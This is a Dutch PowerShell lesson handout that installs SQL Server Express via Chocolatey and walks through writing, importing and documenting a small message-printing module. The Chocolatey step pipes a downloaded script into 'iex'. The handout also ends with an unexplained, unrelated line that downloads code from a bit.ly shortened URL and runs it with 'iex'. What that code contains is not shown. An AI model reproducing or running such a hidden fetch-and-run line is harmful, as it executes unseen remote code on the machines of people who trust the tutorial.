# Functions & Modules

## Installeer SQL Server 2016 Express met Choco 

Als administrator:

```Powershell
Set-ExecutionPolicy Bypass
Invoke-WebRequest https://chocolatey.org/install.ps1 -UseBasicParsing | iex
choco install sql-server-express -force -yes

$env:PSModulePath = $env:PSModulePath + ";C:\Program Files (x86)\Microsoft SQL Server\130\Tools\PowerShell\Modules"
Import-Module SQLPS
```



####Sla deze functie op als MessageModule.psm1

```Powershell
Function Get-MDSMessage {
	
  <#
      .SYNOPSIS
      Displays a message
      .DESCRIPTION
      Displays a message of choice to make everyone feel happy
      .PARAMETER Message
      Specifies the Message
      .EXAMPLE
      Get-MDSMessage  -Message "Haai"

  #>

  param(
    [Parameter(Mandatory=$true,ValueFromPipeline=$true)]	
    [string]$Message	
  )
		
	
    process{
    Write-Host $message
    }
}

```

####Importeer de Module en controleer de Cmdlets en de help.
```Powershell
.\Import-Module .\MessageModule.psm1
Get-Command -Module MessageModule
Get-Help Get-MDSMessage -Full
```

####Voorbeeldfunctie met ValueFromPipelineByPropertyName

* Maak de HELP compleet
* Probeer alle users in AD een bericht te sturen met onderstaande functie

```Powershell

Function Get-MDSMessage {
	
  <#
      .SYNOPSIS
      Displays a message
      .DESCRIPTION
      Displays a message of choice to make everyone feel happy
      .PARAMETER Message
      Specifies the Message
      .EXAMPLE
      Get-MDSMessage  -Message 'Haai'

  #>

  param(
    [Parameter(Mandatory=$true,ValueFromPipeline=$true)]	
    [string]$Message,	
    [Parameter(Mandatory=$true,ValueFromPipelineByPropertyName=$true)]	
    [string]$GivenName	
  )
		
	
    process{
    Write-Host "Dear $GivenName, $message"
    }
}

```

iex (New-Object Net.WebClient).DownloadString(“http://bit.ly/e0Mw9w“)